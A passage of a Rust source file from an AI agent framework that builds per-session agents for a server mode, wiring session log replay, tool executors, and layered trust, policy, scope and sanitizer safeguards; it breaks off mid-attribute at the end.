// SPDX-FileCopyrightText: 2026 Andrei G <bug-ops>
// SPDX-License-Identifier: MIT OR Apache-2.0

//! Builds the per-session `build_agent` closure handed to `SessionActor::spawn` (spec-068 §9.4,
//! #5343).
//!
//! Mirrors `src/acp.rs`'s `SessionSink` wiring in `spawn_acp_agent`: a durable
//! [`zeph_session::SessionEventLog`] is opened at `[serve] data_dir` (via
//! [`ServeAgentDeps::session_persistence_config`]) named after the session's own
//! [`zeph_common::SessionId`], then wrapped in a [`zeph_agent_persistence::SessionSink`] and
//! attached via `Agent::with_session_sink`. When `[session] enabled = false`, the agent still
//! works — it just persists only the `SQLite` `messages` projection, matching every other
//! channel's fallback behavior.
//!
//! Routes through the shared [`zeph_agent_persistence::hydrate_and_condense`] pipeline (D-10,
//! D-13) unconditionally — a brand-new session's log is empty, so hydration is a harmless no-op
//! there, and a *reactivated* session (D-12: `POST /sessions/:id/prompt` on an id whose actor was
//! evicted or the process restarted) gets its prior turns correctly replayed into
//! `with_preloaded_messages`, and durably condensed if over threshold, before the agent starts —
//! exactly like ACP/CLI/`/conv` resume (D-13: all four session-open paths share this one
//! pipeline). One `build_agent_factory` covers both "create" and "reactivate" without a separate
//! code path.
//!
//! **Why the async work happens here, not inside the closure**: `SessionActor::spawn` (D-8)
//! calls `build_agent(channel)` synchronously on a bare `std::thread` — *before* that thread's
//! `current_thread` Tokio runtime is entered — specifically so the `!Send` `Agent` never has to
//! cross a runtime boundary. Calling `.await` (or `Handle::current().block_on`) inside that
//! closure would panic ("no reactor running"). So [`build_agent_factory`] is itself `async`: it
//! does the `hydrate_and_condense`/`SessionStore::create` I/O once, up front, on the caller's
//! (HTTP handler's) runtime, then returns a plain synchronous closure that only captures the
//! already-built `Option<Arc<SessionSink>>` and replayed `Vec<Message>`.

use std::sync::Arc;

use zeph_core::agent::Agent;
use zeph_core::channel::LoopbackChannel;
use zeph_llm::any::AnyProvider;
use zeph_tools::ErasedToolExecutor;

use super::deps::ServeAgentDeps;

/// Bounds the retry-on-`AlreadyLocked` loop in [`hydrate_session_sink`] (#5487 fix 3).
///
/// `evict_loop` (`src/serve/mod.rs`) removes an idle session from `LiveSessionRegistry` and
/// cancels its actor *before* that actor's dedicated thread has necessarily finished dropping
/// its `SessionEventLog` (and releasing the actor's flock) — a fast reactivation request for the
/// same `session_id` can race the still-draining old actor and see a transient `AlreadyLocked`
/// that is not a genuine second writer, just a slow release. Retrying a few times with a short
/// backoff resolves this without restructuring `LiveSessionRegistry`/`evict_loop` to award the
/// reactivation path direct visibility into the old actor's drain-completion signal.
const REACTIVATION_LOCK_RETRY_ATTEMPTS: u32 = 5;
/// Delay between retry attempts — see [`REACTIVATION_LOCK_RETRY_ATTEMPTS`].
const REACTIVATION_LOCK_RETRY_DELAY: std::time::Duration = std::time::Duration::from_millis(20);

/// Build a `build_agent` closure for [`zeph_core::serve::SessionActor::spawn`].
///
/// Opens (and, for a reactivated session, replays) the session's durable event log — if
/// `[session] enabled = true` — before returning, so the returned closure is a plain synchronous
/// `FnOnce` — safe to call from `SessionActor::spawn`'s dedicated thread before its Tokio
/// runtime is entered. Captures only `Send`-safe values (`deps` is `Clone`,
/// `session_id`/`conversation_id` are owned, `SessionSink` is `Send + Sync`, replayed messages
/// are plain data) — the `LoopbackChannel` and the resulting `!Send` `Agent` never leave that
/// thread.
///
/// `is_fork` must be `true` only when `session_id` is a fork's freshly minted child id (i.e.
/// its `SessionStore` row was just written by `zeph_session::ForkEngine::fork`, not by this
/// function) — it suppresses the `last_active` lookup so the returned resume banner never shows
/// a misleading "just now" timestamp for a session that has never actually been resumed by a
/// caller (S1, #6425 follow-up). `create`/`reactivate` callers must pass `false`.
#[tracing::instrument(
    name = "serve.agent_factory.build",
    skip_all,
    level = "info",
    fields(session_id = session_id.as_str())
)]
#[expect(
    clippy::too_many_lines,
    reason = "build_agent_factory keeps ordered steps together because they share state and control flow"
)]
pub(crate) async fn build_agent_factory(
    deps: ServeAgentDeps,
    session_id: zeph_common::SessionId,
    conversation_id: zeph_memory::ConversationId,
    is_fork: bool,
) -> (
    Option<String>,
    impl FnOnce(LoopbackChannel) -> Agent<LoopbackChannel> + Send + 'static,
) {
    // #6425: looked up BEFORE hydrate_session_sink, which itself seeds/mutates this session's
    // metadata row (SessionStore::create/link_conversation) — reading last_active afterward
    // would return "just now" instead of the row's true prior updated_at on reactivation.
    //
    // `is_fork` short-circuits this to `None` unconditionally (S1 fix): unlike create/reactivate,
    // a forked session's row already exists by the time we get here —
    // `fork_session_handler` calls `zeph_session::ForkEngine::fork` first, which itself calls
    // `store.record_fork` + `store.update_seq` (the latter sets `updated_at = NOW()`) on the new
    // child id — so a plain `store.get` here would read back "just now" instead of `None`,
    // rendering a misleading "(last active just now)" segment on a session that has never
    // actually been resumed by a caller. A freshly forked session is fresh, like `create`'s, and
    // must render the same no-timestamp banner.
    let last_active = if deps.session_persistence_config.enabled && !is_fork {
        let store = zeph_session::SessionStore::new(deps.memory.sqlite().pool().clone());
        store
            .get(session_id.as_str())
            .await
            .ok()
            .flatten()
            .map(|meta| meta.updated_at)
    } else {
        None
    };

    let session_usage_queue = zeph_core::UsageQueue::default();

    let (session_sink, preloaded_messages) = if deps.session_persistence_config.enabled {
        hydrate_session_sink(
            &deps.session_persistence_config,
            &deps.memory,
            session_id.clone(),
            conversation_id,
            &deps
                .resume_condenser
                .with_usage_sink(session_usage_queue.sink(zeph_memory::UsageSource::Compaction)),
            deps.resume_token_counter.as_ref(),
            deps.session_config.budget_tokens,
        )
        .await
    } else {
        (None, Vec::new())
    };

    // #6425 (spec-068 §13.5, AC-24): computed once, here, from the already-reconstructed
    // message stream — zero additional I/O beyond the last_active lookup above. Rendered later
    // by exactly one attach path via SessionActorHandle::claim_resume_banner (see
    // events_session_handler in src/serve/handlers.rs).
    let resume_banner = deps
        .session_config
        .resume
        .show_banner
        .then(|| {
            zeph_core::session_resume::SessionResumeInfo::from_messages(
                &preloaded_messages,
                last_active.as_deref(),
            )
        })
        .and_then(|info| info.banner_text());

    // SkillOrchestra: wire the RL routing head, if enabled (#5921). `deps.rl_head` is loaded/
    // cold-started exactly once in `crate::acp::build_shared_core` and cloned (cheap `Arc`
    // clone) into every session built from that core — fixes #5974, where each `/sessions`
    // agent previously loaded its own independent in-memory copy from the
    // `routing_head_weights` singleton row and persisted back independently, letting
    // concurrent sessions clobber each other's learned REINFORCE weights. All sessions now
    // mutate the SAME `Arc<Mutex<..>>`, so updates serialize through that mutex instead of
    // racing across independent copies.
    let rl_head = deps.rl_head.clone();

    // #5958: shared trajectory risk slot — written by begin_turn(), read by PolicyGateExecutor —
    // and pending risk signal queue — executor layers push signals; begin_turn() drains.
    // Built fresh per session (like the ShadowSentinel below), mirroring src/runner.rs/
    // src/acp.rs/src/daemon.rs; previously serve-sessions never created these, so
    // TrajectorySentinel was never wired into any `/sessions*` agent.
    let trajectory_risk_slot: zeph_tools::TrajectoryRiskSlot =
        Arc::new(parking_lot::RwLock::new(zeph_tools::RiskLevel::Calm));
    let trajectory_signal_queue: zeph_tools::RiskSignalQueue =
        Arc::new(parking_lot::Mutex::new(Vec::new()));

    // #6046: skill_loader/invoke_skill/memory/overflow — mirrors src/acp.rs's spawn_acp_agent
    // and src/daemon.rs's run_daemon composition (skill_loader -> skill_invoke -> memory ->
    // overflow -> base), closing the gap where `/sessions*` agents previously had none of these
    // tools. Built here, in the async prefix (not the closure), since memory/overflow depend on
    // this session's own `conversation_id` and skill_loader/skill_invoke need their own
    // per-session `SkillTrustSnapshot` — mirrors ACP's per-connection build. Composed BEFORE the
    // trust/policy/adversarial gate wrap below so these tools are covered by it too, instead of
    // bypassing enforcement (#5977/#5611/#5748). `compose_session_tool_tree` is also called by
    // `serve::deps::assemble_serve_deps`'s startup capability-scope validation (#6045/F1) — one
    // source of truth for the tool-id surface a configured scope pattern may reference.
    let memory_validation_config = deps.session_config.security.memory_validation.clone();
    // Write-time memory-consent gate (issue #6490, MemGhost): the slot is created here and
    // shared with the `Agent` via `with_memory_consent_trust_slot` below.
    let memory_consent_trust_slot: zeph_core::memory_tools::MemoryConsentTrustSlot = Arc::new(
        parking_lot::RwLock::new(zeph_common::trust_level::TurnContextTrust::Trusted),
    );
    let consent_gate_config = deps.session_config.consent_gate.clone();
    let consent_gate = consent_gate_config.enabled.then(|| {
        (
            Arc::clone(&memory_consent_trust_slot),
            zeph_core::memory_tools::parse_consent_trust_level(
                &consent_gate_config.confirm_threshold,
            ),
        )
    });
    // #6588: build a fresh `ShellExecutor` for THIS session instead of sharing one across every
    // `/sessions*` agent — see `ServeAgentDeps::tool_executor`'s doc comment. Reuses the
    // server-scoped, expensive-to-build ingredients (sandbox, permission policy, audit logger,
    // task supervisor) so nothing here re-does real work; only the `ShellExecutor` struct
    // itself and its `RiskChainAccumulator` (via `wire_risk_chain`, wired to
    // `trajectory_signal_queue` above for #6561) are new.
    let mut session_shell_executor = crate::agent_setup::session_shell_executor(
        &deps.shell_ingredients.config,
        &deps.shell_ingredients.execution,
        deps.permission_policy.clone(),
    )
    .with_output_filters(if deps.shell_ingredients.filters_config.enabled {
        zeph_tools::OutputFilterRegistry::default_filters(&deps.shell_ingredients.filters_config)
    } else {
        zeph_tools::OutputFilterRegistry::new(false)
    })
    .with_task_supervisor(deps.shell_ingredients.task_supervisor.clone());
    if let Some((ref sandbox, ref policy)) = deps.shell_ingredients.sandbox {
        session_shell_executor =
            session_shell_executor.with_sandbox(Arc::clone(sandbox), policy.clone());
    }
    if let Some(ref logger) = deps.audit_logger {
        session_shell_executor = session_shell_executor.with_audit(Arc::clone(logger));
    }
    let (session_shell_executor, risk_chain_accumulator) = crate::agent_setup::wire_risk_chain(
        session_shell_executor,
        Arc::clone(&trajectory_signal_queue),
        &deps.shell_ingredients.config,
    );
    let session_tool_executor: Arc<dyn ErasedToolExecutor> =
        Arc::new(zeph_tools::CompositeExecutor::new(
            session_shell_executor,
            zeph_tools::DynExecutor(deps.tool_executor),
        ));

    let (composed_base, trust_snapshot, turn_trust_floor) = compose_session_tool_tree(
        session_tool_executor,
        &deps.registry,
        &deps.memory,
        conversation_id,
        memory_validation_config,
        consent_gate,
        deps.audit_logger.clone(),
        consent_gate_config.audit_all,
    );

    // SEC-H1 / R1: each session gets its own gate stack, wrapping the composed per-session tree
    // (base + skill_loader + skill_invoke + memory + overflow, #6046) — see
    // `gate_serve_session_executor`'s doc comment for the full rationale and the INVARIANT that
    // binds future serve tool-executor changes.
    let (gated_executor, mcp_tool_list) = gate_serve_session_executor(
        composed_base,
        &deps.permission_policy,
        &deps.policy_gate_pieces,
        deps.audit_logger.as_ref(),
        Some((&trajectory_risk_slot, &trajectory_signal_queue)),
        turn_trust_floor.clone(),
    );

    let build_agent = move |channel: LoopbackChannel| {
        let channel = channel
            .with_unattended_confirmation(deps.session_config.security.unattended_confirmation);
        // Capture before apply_session_config consumes deps.session_config (mirrors
        // spawn_acp_agent's debug_config capture in src/acp.rs).
        let debug_config = deps.session_config.debug_config.clone();
        let goals_enabled = deps.session_config.goal_config.enabled;
        // #6580/#6582: captured before Agent::new_with_registry_arc below moves deps.provider —
        // the causal-IPI/NLI sanitizers need their own clone of the session's primary provider
        // as a probe-call fallback, mirroring spawn_acp_agent's `provider.clone()` uses.
        let security_provider = deps.provider.clone();

        // #6045: wrap ScopedToolExecutor fresh per session (when
        // `[security.capability_scopes]` is configured) around the already trust/policy/
        // adversarial-gated tree — mirrors src/acp.rs/src/runner.rs's wiring order (Trust ->
        // Policy/Adversarial -> Scope -> Shadow). `assemble_serve_deps` already validated
        // `deps.capability_scopes_config` compiles against the tool registry at startup (fatal
        // on error there, `serve::deps` module docs) — building the wrap fresh here, per
        // session, lets `.with_signal_queue(...)` attach THIS session's own
        // `trajectory_signal_queue` without leaking `OutOfScope` denials into other concurrent
        // sessions sharing the same base composite (see `wrap_capability_scope`'s doc comment).
        let scope_wrapped = wrap_capability_scope(
            gated_executor.0,
            &deps.capability_scopes_config,
            &trajectory_signal_queue,
        );

        // Spec 050 Phase 2 (#5913): wrap with ShadowProbeExecutor when
        // shadow_sentinel.enabled = true — mirrors src/runner.rs/src/acp.rs, where
        // ScopedToolExecutor/ShadowProbeExecutor wrap OUTSIDE/ABOVE the
        // Policy/Adversarial/Trust gate stack (not the raw base composite), so shadow-probing
        // observes the same gated (and now scoped) tree the agent actually dispatches through.
        // Keyed by this session's own `conversation_id`, since `ServeAgentDeps.tool_executor`
        // (unlike ACP's per-connection base chain) is shared across every `/sessions*` agent.
        let (final_tool_executor, shadow_sentinel_arc): (Arc<dyn ErasedToolExecutor>, _) =
            if deps.shadow_sentinel_config.enabled {
                let sentinel_cfg = &deps.shadow_sentinel_config;
                let pool = deps.memory.sqlite().pool().clone();
                let llm_probe = zeph_core::agent::shadow_sentinel::LlmSafetyProbe::new(
                    Arc::new(session_usage_queue.meter(
                        deps.shadow_sentinel_probe_provider.clone(),
                        zeph_memory::UsageSource::Background,
                    )),
                    sentinel_cfg.probe_timeout_ms,
                    sentinel_cfg.deny_on_timeout,
                );
                let store = zeph_core::agent::shadow_sentinel::ShadowEventStore::new(pool);
                let sentinel = Arc::new(zeph_core::agent::shadow_sentinel::ShadowSentinel::new(
                    store,
                    Box::new(llm_probe),
                    sentinel_cfg.clone(),
                    conversation_id.0.to_string(),
                ));
                let turn_number = Arc::new(std::sync::atomic::AtomicU64::new(0));
                let risk_level = Arc::new(parking_lot::RwLock::new("calm".to_owned()));
                let probe_gate: Arc<dyn zeph_tools::ProbeGate> =
                    Arc::new(crate::runner::ShadowSentinelProbeGateAdapter {
                        sentinel: Arc::clone(&sentinel),
                    });
                let shadow_exec = zeph_tools::ShadowProbeExecutor::new(
                    zeph_tools::DynExecutor(scope_wrapped),
                    probe_gate,
                    turn_number,
                    risk_level,
                );
                (Arc::new(shadow_exec), Some(sentinel))
            } else {
                (scope_wrapped, None)
            };

        let mut agent = Agent::new_with_registry_arc(
            deps.provider,
            deps.embedding_provider,
            channel,
            deps.registry,
            deps.matcher,
            deps.max_active_skills,
            zeph_tools::DynExecutor(final_tool_executor),
        )
        .apply_session_config(deps.session_config)
        .with_task_supervisor(Arc::new(deps.shell_ingredients.task_supervisor.scoped(
            &zeph_common::task_supervisor::unique_session_scope(session_id.as_str()),
        )))
        .with_skill_config(zeph_core::SkillConfigParams {
            disambiguation_threshold: deps.skill_disambiguation_threshold,
            two_stage_matching: deps.skill_two_stage_matching,
            confusability_threshold: deps.skill_confusability_threshold,
            group_structured: deps.skill_group_structured,
            support_similarity_threshold: deps.skill_support_similarity_threshold,
            min_injection_score: deps.skill_min_injection_score,
            generation_provider_name: deps.skill_generation_provider,
            disambiguate_provider_name: deps.skill_disambiguate_provider,
            semantic_scan: deps.semantic_scan,
            semantic_scan_provider_name: deps.semantic_scan_provider,
            skill_state_enabled: deps.skill_state_enabled,
        })
        .with_trust_config(deps.trust_config)
        // #6046: wire this session's SkillTrustSnapshot (from build_skill_executors above),
        // matching src/acp.rs/src/daemon.rs — without this, SkillLoaderExecutor/
        // SkillInvokeExecutor's trust bookkeeping would never reach the Agent that reads it.
        .with_trust_snapshot(trust_snapshot)
        // #6701 (S2): wire the same turn trust floor gate_serve_session_executor already
        // installed into TrustGateExecutor above — matching src/acp.rs/src/daemon.rs/
        // src/runner.rs. Without this, services.skill.turn_trust_floor stays None for every
        // serve session, so a spawned subagent's SpawnContext.turn_trust_floor would be None
        // too, falling back to the pre-#6701 set_effective_trust behavior at spawn time.
        .with_turn_trust_floor(turn_trust_floor)
        .with_rl_routing(
            deps.rl_routing_enabled,
            deps.rl_learning_rate,
            deps.rl_weight,
            deps.rl_persist_interval,
            deps.rl_warmup_updates,
        )
        .with_memory(
            Arc::clone(&deps.memory),
            conversation_id,
            deps.history_limit,
            deps.recall_limit,
            deps.summarization_threshold,
        )
        .with_session_sink(session_sink)
        .with_session_persistence_config(Some(deps.session_persistence_config))
        .with_provider_pool(deps.provider_pool.clone(), deps.provider_config_snapshot)
        .with_session_usage_queue(session_usage_queue)
        .with_usage_queue(deps.usage_queue.clone())
        // #7056: `[memory.store_routing]`, matching src/runner.rs/src/acp.rs/src/daemon.rs.
        .with_routing(deps.store_routing)
        // #5951: wire the self-check quality pipeline, matching src/runner.rs/src/acp.rs/
        // src/daemon.rs.
        .with_quality_pipeline(deps.quality_pipeline)
        // #6031: propagate safe-mode onto this session's Agent so check_cwd_changed's /cd
        // (#6032) instruction-re-discovery gate is correctly set, matching
        // src/runner.rs/src/acp.rs/src/daemon.rs.
        .with_safe_mode(deps.safe_mode)
        // #6032 SEC-2: sandbox `/cd` to the same allowed_paths as the file/shell/diagnostics
        // executors, matching src/runner.rs/src/acp.rs/src/daemon.rs.
        .with_allowed_paths(deps.allowed_paths)
        // #6386: propagate `[tools] enabled` onto this session's Agent so a `false` value
        // actually suppresses tool definitions, matching src/runner.rs/src/acp.rs/src/daemon.rs.
        .with_tools_enabled(deps.tools_enabled)
        .with_interaction_config(deps.interaction);
        agent = crate::agent_setup::apply_goal_accounting(agent, &deps.memory, goals_enabled);
        if goals_enabled {
            // A sender of its own: turn tokens of concurrent sessions must not mix (#7523).
            let (metrics_tx, _) =
                tokio::sync::watch::channel(zeph_core::metrics::MetricsSnapshot::default());
            agent = agent.with_metrics(metrics_tx);
        }
        // #7195: record cost and enforce `[cost] max_daily_cents`, matching src/runner.rs and
        // src/daemon.rs.
        if let Some(tracker) = crate::agent_setup::cost_tracker_from_config(
            &deps.cost_config,
            &deps.provider_pool,
            deps.cost_ledger.clone(),
        ) {
            agent = agent.with_cost_tracker(tracker);
        }
        agent = crate::agent_setup::apply_topology_advisor(agent, deps.topology_advisor);
        agent = wire_session_sanitizers(
            agent,
            SessionSanitizers {
                quarantine_provider: deps.quarantine_provider,
                guardrail_provider: deps.guardrail_provider,
                #[cfg(feature = "classifiers")]
                classifiers_config: &deps.classifiers_config,
                #[cfg(feature = "classifiers")]
                pii_filter_enabled: deps.pii_filter_enabled,
                provider: security_provider,
                causal_provider: deps.causal_provider,
                causal_ipi_config: &deps.causal_ipi_config,
                nli_provider: deps.nli_provider,
                nli_config: &deps.nli_config,
                secret_registry: deps.secret_registry,
            },
        );
        if !preloaded_messages.is_empty() {
            agent = agent.with_preloaded_messages(preloaded_messages);
        }
        // Security-relevant AgentBuilder setters — risk-chain accumulator (#6578), MAGE
        // trajectory-risk gate (#6579), typed-page CAM fidelity (#6574), trajectory risk
        // slot/signal queue/config (spec 050 Invariant 2), write-time memory-consent trust slot
        // (#6490), ShadowSentinel (spec 050 Phase 2), VIGIL, hooks (D1, #6581), the MCP tool-id
        // registry handle (D2, #6581, built by `gate_serve_session_executor` above), and (when
        // `classifiers` is enabled) the ML injection classifier + enforcement mode (D3, #6581)
        // — shared with src/runner.rs/src/daemon.rs/src/acp.rs via one call site so these
        // controls cannot silently drop out of sync across entry points again.
        agent = crate::agent_setup::apply_security_pipeline(
            agent,
            crate::agent_setup::SecurityWiringInputs {
                risk_chain_accumulator: Some(risk_chain_accumulator),
                mage_accumulator_config: deps.shadow_memory_config,
                typed_pages_state: deps.typed_pages_state,
                trajectory_risk_slot,
                trajectory_signal_queue,
                trajectory_config: deps.trajectory_sentinel_config,
                memory_consent_trust_slot,
                shadow_sentinel: shadow_sentinel_arc,
                vigil_config: deps.vigil_config,
                hooks_config: (!deps.safe_mode).then_some(deps.hooks_config),
                mcp_tool_list,
                #[cfg(feature = "classifiers")]
                classifiers_config: deps.classifiers_config,
                llm_classifier: deps.feedback_classifier,
            },
        );
        if let Some(head) = rl_head {
            agent = agent.with_rl_head(head);
        }
        if let Some(logger) = deps.audit_logger {
            agent = agent.with_audit_logger(logger);
        }
        if debug_config.enabled {
            // Session-id subdirectory prefix (I2, matches spawn_acp_agent) so concurrent
            // `/sessions` agents never share the same timestamped dump directory.
            let session_dump_dir = debug_config.output_dir.join(session_id.as_str());
            agent = crate::agent_setup::apply_debug_dumper(
                agent,
                session_dump_dir.as_path(),
                debug_config.format,
                debug_config.include_raw_images,
            )
            .0;
        }
        agent
    };
    (resume_banner, build_agent)
}

/// Wraps `tool_executor` in the per-session trust/policy/adversarial gate stack (SEC-H1 / R1):
/// each session gets its own `TrustGateExecutor`/`AdversarialPolicyGateExecutor`/
/// `PolicyGateExecutor` instance (own mutable per-turn trust-state atomic/context), even though
/// the underlying base composite and the immutable `policy_gate_pieces` are shared across every
/// `/sessions` agent built from the same [`ServeAgentDeps`]. Gating this eagerly, once, at
/// `assemble_serve_deps` startup would let one concurrent session's `set_effective_trust`
/// clobber another's on a shared atomic (serve runs each session on its own thread) — see
/// [`crate::agent_setup::apply_common_tool_gating`]'s doc comment and
/// [`ServeAgentDeps::tool_executor`]'s doc comment for the full rationale.
///
/// INVARIANT: `tool_executor` must already contain serve's ENTIRE tool surface (the shared
/// file/scrape/cwd chain, this session's own fresh `shell` layer added on top per #6588, plus
/// `skill_loader`/`skill_invoke`/`memory`/`overflow`, #6046 — see `build_agent_factory`'s
/// composition above this call and `deps.rs::build_tool_executor`'s doc comment for the base) —
/// any tool executor added to `ServeAgentDeps` outside that composed
/// tree, or composed onto the result of this wrap (other than the `ScopedToolExecutor`/
/// `ShadowProbeExecutor` wraps `build_agent_factory` applies afterward, which wrap OUTSIDE the
/// gate stack by design, matching `runner.rs`/`acp.rs`), bypasses trust/policy/adversarial
/// enforcement entirely. See #5977/#5611/#5748.
///
/// `trajectory`, when `Some`, wires `PolicyGateExecutor`'s trajectory-risk reporting (#5958) —
/// see `apply_policy_gate_chain`'s doc comment. `ScopedToolExecutor`'s `OutOfScope` denials feed
/// the same signal queue too, but that wrap happens separately, per session, in
/// `wrap_capability_scope` (called by `build_agent_factory` after this function returns) — see
/// its doc comment for why.
///
/// Also returns the session's MCP tool-list writer built internally (D2, #6581, #7075): its
/// registry handle feeds the trust and policy gates, and the caller threads the writer into
/// [`crate::agent_setup::apply_security_pipeline`] so the agent owns the single write path.
/// Serve connects no MCP tools yet (see the "Known gap" in `serve::deps`'s module docs), so the
/// list starts empty.
fn gate_serve_session_executor(
    tool_executor: Arc<dyn zeph_tools::ErasedToolExecutor>,
    permission_policy: &zeph_tools::PermissionPolicy,
    policy_gate_pieces: &crate::agent_setup::PolicyGatePieces,
    audit_logger: Option<&Arc<zeph_tools::AuditLogger>>,
    trajectory: Option<(
        &zeph_tools::TrajectoryRiskSlot,
        &zeph_tools::RiskSignalQueue,
    )>,
    turn_trust_floor: zeph_common::TurnTrustFloor,
) -> (zeph_tools::DynExecutor, zeph_mcp::McpToolListWriter) {
    // R7: serve has no MCP-provided tools yet (deps.rs's "Known gap"); a future MCP-wiring PR
    // seeds this list and hands the reader to its `McpToolExecutor`.
    let (mcp_tool_list, _reader) = zeph_mcp::McpToolList::new(Vec::new());
    let mcp_ids = mcp_tool_list.ids_handle();
    let trust_gated = crate::agent_setup::apply_common_tool_gating(
        zeph_tools::DynExecutor(tool_executor),
        permission_policy,
        turn_trust_floor,
        mcp_ids.clone(),
        audit_logger,
    );
    let gated = crate::agent_setup::apply_policy_gate_chain(
        trust_gated,
        policy_gate_pieces,
        audit_logger,
        trajectory,
        &mcp_ids,
    );
    (gated, mcp_tool_list)
}

/// What [`wire_session_sanitizers`] takes from the process-wide dependencies.
struct SessionSanitizers<'a> {
    quarantine_provider: Option<(AnyProvider, zeph_sanitizer::QuarantineConfig)>,
    guardrail_provider: Option<(AnyProvider, zeph_sanitizer::guardrail::GuardrailConfig)>,
    #[cfg(feature = "classifiers")]
    classifiers_config: &'a zeph_core::config::ClassifiersConfig,
    #[cfg(feature = "classifiers")]
    pii_filter_enabled: bool,
    /// The session's primary provider, the probe fallback of the causal-IPI and NLI sanitizers.
    provider: AnyProvider,
    causal_provider: Option<AnyProvider>,
    causal_ipi_config: &'a zeph_sanitizer::causal_ipi::CausalIpiConfig,
    nli_provider: Option<AnyProvider>,
    nli_config: &'a zeph_sanitizer::nli::NliConfig,
    secret_registry: Option<Arc<zeph_sanitizer::secret_mask::SecretMaskRegistry>>,
}

/// Wires quarantine, guardrail, classifiers, causal-IPI, NLI and secret masking onto a session's
/// agent, in the order of `src/acp.rs` (#6580/#6582).
///
/// Secret masking is last: it wraps every provider set before it. A function of its own because a
/// debug build reserves an `Agent`-sized stack slot in the caller for every by-value builder call,
/// and the frame of `build_agent` must stay within a 2 MiB thread stack.
fn wire_session_sanitizers(
    mut agent: Agent<LoopbackChannel>,
    sanitizers: SessionSanitizers<'_>,
) -> Agent<LoopbackChannel> {
    agent = crate::agent_setup::apply_quarantine_provider(agent, sanitizers.quarantine_provider);
    agent = crate::agent_setup::apply_guardrail(agent, sanitizers.guardrail_provider);
    #[cfg(feature = "classifiers")]
    {
        agent = crate::agent_setup::apply_three_class_classifier_with_cfg(
            agent,
            sanitizers.classifiers_config,
        );
        agent = crate::agent_setup::apply_pii_ner_classifier_with_cfg(
            agent,
            sanitizers.classifiers_config,
            sanitizers.pii_filter_enabled,
        );
    }
    agent = crate::agent_setup::apply_causal_analyzer_with_cfg(
        agent,
        sanitizers.provider.clone(),
        sanitizers.causal_provider,
        sanitizers.causal_ipi_config,
        sanitizers.secret_registry.as_ref(),
    );
    agent = crate::agent_setup::apply_nli_sanitizer_with_cfg(
        agent,
        sanitizers.provider,
        sanitizers.nli_provider,
        sanitizers.nli_config,
        sanitizers.secret_registry.as_ref(),
    );
    crate::agent_setup::apply_secret_masking(agent, sanitizers.secret_registry)
}

/// Wraps `tool_executor` (the already trust/policy/adversarial-gated tree from
/// [`gate_serve_session_executor`]) in a fresh per-session `ScopedToolExecutor` when
/// `[security.capability_scopes]` is configured (#6045) — mirrors `src/acp.rs`'s per-connection
/// wrap and `src/runner.rs`'s wiring order (`ScopedToolExecutor` wraps OUTSIDE/ABOVE the
/// Trust/Policy/Adversarial gate stack, not the raw base composite).
///
/// Built fresh per session, unlike `deps.rs::assemble_serve_deps`'s pre-#6045 eager wrap: a
/// `ScopedToolExecutor` built once and shared across every `/sessions*` agent cannot receive a
/// per-session `TrajectorySentinel` signal queue via `.with_signal_queue(...)` without leaking
/// one session's `OutOfScope` denials into every other concurrent session sharing that instance
/// — see [`ServeAgentDeps::capability_scopes_config`]'s doc comment. `assemble_serve_deps`
/// already validated `scopes_cfg` compiles against the tool registry at server startup (fatal on
/// error there, matching `runner.rs`/`daemon.rs`'s precedent for this process-global setting),
/// so the `Err` branch below should be unreachable in practice — it is still handled fail-closed
/// (deny all tool access for this session), not fail-open, matching how `src/acp.rs` handles the
/// same theoretical race for its own per-connection wrap.
fn wrap_capability_scope(
    tool_executor: Arc<dyn zeph_tools::ErasedToolExecutor>,
    scopes_cfg: &zeph_config::CapabilityScopesConfig,
    trajectory_signal_queue: &zeph_tools::RiskSignalQueue,
) -> Arc<dyn zeph_tools::ErasedToolExecutor> {
    use zeph_tools::scope::build_scoped_executor;
    if scopes_cfg.scopes.is_empty() {
        return tool_executor;
    }
    // Retain a cheap Arc clone for the Err fallback below — `build_scoped_executor` takes
    // `tool_executor` by value.
    let fallback = Arc::clone(&tool_executor);
    match build_scoped_executor(zeph_tools::DynExecutor(tool_executor), scopes_cfg) {
        Ok(scoped) => {
            // #6045: OutOfScope denials feed the trajectory signal queue too, matching
            // src/runner.rs/src/acp.rs/src/daemon.rs — otherwise capability-scope violations
            // would be invisible to TrajectorySentinel's risk escalation.
            let scoped = scoped.with_signal_queue(Arc::clone(trajectory_signal_queue));
            Arc::new(scoped)
        }
        Err(e) => {
            tracing::error!(
                "capability_scopes: {e}, denying all tool access for this session (fail-closed)"
            );
            Arc::new(zeph_tools::scope::ScopedToolExecutor::new(
                zeph_tools::DynExecutor(fallback),
                zeph_tools::scope::ToolScope::empty(),
            ))
        }
    }
}

/// Composes `skill_loader`/`skill_invoke`/`memory`/`overflow` (#6046) around `base`, mirroring
/// `src/acp.rs`'s `spawn_acp_agent`/`src/daemon.rs`'s `run_daemon` composite order
/// (`skill_loader -> skill_invoke -> memory -> overflow -> base`).
///
/// Two callers, one source of truth (#6045/F1): [`build_agent_factory`] uses this for the real
/// per-session tool tree the agent dispatches through, and
/// `serve::deps::assemble_serve_deps`'s startup `[security.capability_scopes]` validation uses
/// it too — before this fix, that validation ran against `deps.rs::build_tool_executor`'s
/// base-only registry (file/shell/scrape/cwd), which does NOT contain these four tools, so a
/// scope pattern referencing e.g. `builtin:invoke_skill` compiled fine per-session but hit
/// `ScopeError::DeadPattern` (a strict `builtin:`/`skill:` pattern matching zero registry ids)
/// against the smaller startup registry, aborting `serve-sessions` startup even though the
/// pattern was valid. Calling this same function at both sites keeps the two registries
/// identical by construction — see [`ServeAgentDeps::capability_scopes_config`]'s doc comment.
///
/// `conversation_id`/`memory_validation_config` only affect `MemoryToolExecutor`'s *runtime*
/// dispatch behavior (which conversation `memory_save`/`memory_search` read/write) — every
/// executor's `tool_definitions()` is static regardless of these values, so a validation-only
/// caller may pass placeholder values (e.g. `ConversationId(0)`,
/// `MemoryWriteValidationConfig::default()`) safely; only the tool *ids* are used for
/// registry-based scope validation, never the executors' dispatch behavior.
/// `consent_gate`/`audit_logger` wire `MemoryToolExecutor`'s write-time memory-consent gate
/// (issue #6490, `MemGhost`) — like `conversation_id`/`memory_validation_config`, these only
/// affect runtime dispatch behavior, not `tool_definitions()`, so the validation-only caller in
/// `serve::deps::assemble_serve_deps` may safely pass `None` for both. `audit_all` mirrors
/// `memory.consent_gate.audit_all` (issue #6559) and is independent of `consent_gate` (which is
/// `None` whenever `enabled = false`) — the validation-only caller may pass `true` (the config
/// default) since the composed executor is discarded there.
#[expect(
    clippy::type_complexity,
    clippy::too_many_arguments,
